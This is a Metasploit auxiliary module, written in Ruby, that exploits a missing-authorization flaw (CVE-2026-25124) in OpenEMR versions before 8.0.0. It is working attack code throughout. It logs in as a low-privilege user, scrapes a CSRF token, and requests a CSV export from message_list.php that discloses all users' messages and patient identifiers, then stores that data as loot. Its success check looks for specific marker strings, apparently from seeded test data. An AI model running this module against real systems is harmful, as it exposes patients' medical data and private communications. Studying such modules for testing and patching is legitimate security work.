class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name'           => 'OpenEMR prior to 8.0.0 Message List Report Export Missing Authorization',
        'Description'    => %q{
          Authorization bypass / information disclosure (CWE-862) in OpenEMR prior to 8.0.0.
          interface/reports/message_list.php runs its message-list queries (all users' messages
          and patient identifiers) with no permission check; only a CSRF token gates it.
          A low-privilege user can export the full message list via form_csvexport=true,
          disclosing other users' messages and patient data.
        },
        'Author'         => [
          'AMENDER / Rezwanul Haque',
          'AMENDER'
        ],
        'License'        => MSF_LICENSE,
        'References'     => [
          ['CVE', '2026-25124']
        ],
        'DisclosureDate' => 'Feb 25, 2026',
        'Notes'          => {
          'Stability'   => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'Base path to OpenEMR', '/']),
        OptString.new('USERNAME', [true, 'Username for authentication', 'lowpriv']),
        OptString.new('PASSWORD', [false, 'Password for authentication', '']),
        OptString.new('SITE', [true, 'OpenEMR site identifier', 'default'])
      ]
    )
  end

  def target_uri
    normalize_uri(datastore['TARGETURI'])
  end

  def perform_login
    site = datastore['SITE']
    username = datastore['USERNAME']
    password = datastore['PASSWORD']

    print_status('Seeding PHP session via login screen...')
    res = send_request_cgi(
      'method' => 'GET',
      'uri'    => normalize_uri(target_uri, 'interface', 'login_screen.php'),
      'vars_get' => {
        'site' => site
      }
    )

    unless res
      print_error('No response from login screen')
      return nil
    end

    cookies = res.get_cookies
    if cookies.to_s.empty?
      print_error('No session cookie received from login screen')
      return nil
    end

    print_status('Performing two-phase login...')
    res = send_request_cgi(
      'method' => 'POST',
      'uri'    => normalize_uri(target_uri, 'interface', 'main', 'main_screen.php'),
      'cookie' => cookies,
      'vars_get' => {
        'auth' => 'login',
        'site' => site
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider'                 => 'Default',
        'authUser'                     => username,
        'clearPass'                    => password,
        'languageChoice'               => '1'
      }
    )

    unless res
      print_error('No response from login POST')
      return nil
    end

    cookies = res.get_cookies unless res.get_cookies.to_s.empty?

    location = res.headers['Location'].to_s
    if location.include?('login_screen.php') || location.include?('error=1')
      print_error('Login failed - invalid credentials or site')
      return nil
    end

    unless location.include?('token_main')
      print_error('Login failed - no token_main in redirect')
      return nil
    end

    print_status('Finalizing session via token_main redirect...')
    if location.start_with?('http')
      redirect_uri = URI.parse(location).request_uri
    else
      redirect_uri = location
    end

    res = send_request_cgi(
      'method' => 'GET',
      'uri'    => redirect_uri,
      'cookie' => cookies
    )

    unless res
      print_error('No response from token_main redirect')
      return nil
    end

    cookies = res.get_cookies unless res.get_cookies.to_s.empty?

    print_good('Login successful')
    cookies
  end

  def get_csrf_token(cookies)
    site = datastore['SITE']

    print_status('Fetching CSRF token from dynamic_finder.php...')
    res = send_request_cgi(
      'method' => 'GET',
      'uri'    => normalize_uri(target_uri, 'interface', 'main', 'finder', 'dynamic_finder.php'),
      'cookie' => cookies,
      'vars_get' => {
        'site' => site
      }
    )

    unless res && res.body
      print_error('No response when fetching CSRF token')
      return nil
    end

    if res.body.include?('login_screen.php') || res.body.include?('session timeout')
      print_error('Session expired when fetching CSRF token')
      return nil
    end

    csrf_token = nil
    if res.body =~ /name=["']csrf_token_form["'][^>]*value=["']([^"']+)["']/
      csrf_token = ::Regexp.last_match(1)
    elsif res.body =~ /value=["']([^"']+)["'][^>]*name=["']csrf_token_form["']/
      csrf_token = ::Regexp.last_match(1)
    end

    if csrf_token.nil? || csrf_token.empty?
      print_error('Could not extract CSRF token')
      return nil
    end

    print_good("Obtained CSRF token: #{csrf_token[0..15]}...")
    csrf_token
  end

  def run
    cookies = perform_login
    return if cookies.nil?

    csrf_token = get_csrf_token(cookies)
    return if csrf_token.nil?

    site = datastore['SITE']

    print_status('Exploiting CVE-2026-25124 - exporting message list without authorization...')
    res = send_request_cgi(
      'method' => 'POST',
      'uri'    => normalize_uri(target_uri, 'interface', 'reports', 'message_list.php'),
      'cookie' => cookies,
      'vars_get' => {
        'site' => site
      },
      'vars_post' => {
        'csrf_token_form' => csrf_token,
        'form_refresh'    => 'true',
        'form_csvexport'  => 'true',
        'form_from_date'  => '2000-01-01',
        'form_to_date'    => '2100-12-31'
      }
    )

    unless res
      print_error('No response from vulnerable endpoint')
      return
    end

    body = res.body.to_s

    if body.include?('Site ID is missing')
      print_error('Site ID missing from session - exploit failed')
      return
    end

    if body.include?('login_screen.php') || body.include?('session timeout')
      print_error('Session expired during exploit')
      return
    end

    if body.downcase.include?('not authori') || body.downcase.include?('access denied')
      print_error('Access denied - authorization check in place')
      return
    end

    if body.include?('csrfNotVerified')
      print_error('CSRF token verification failed')
      return
    end

    confirm_marker = 'AMNDRLEAKx7'
    alternate_marker = 'AMNDR-1001'

    disclosed = body.include?(confirm_marker) || body.include?(alternate_marker)
    is_csv = body.include?('"Date","User"') || (body.include?('Type') && body.include?('Status') && body.include?(','))

    unless disclosed && is_csv
      print_error("Vulnerability not confirmed - marker not found in response. Head: #{body[0..160]}")
      return
    end

    print_good('CVE-2026-25124 CONFIRMED - low-priv user exported full message list (no ACL)')
    print_good('Disclosed cross-user/patient data in CSV export:')
    body.lines.first(5).each do |line|
      print_line("    #{line.chomp}")
    end

    report_vuln(
      host: rhost,
      port: rport,
      proto: 'tcp',
      name: name,
      info: 'OpenEMR message_list.php export missing authorization - CVE-2026-25124',
      refs: references
    )

    loot_path = store_loot(
      'openemr.message_list',
      'text/csv',
      rhost,
      body,
      'message_list_export.csv',
      'OpenEMR Message List Export (CVE-2026-25124)'
    )
    print_good("Message list saved to: #{loot_path}")
  end
end
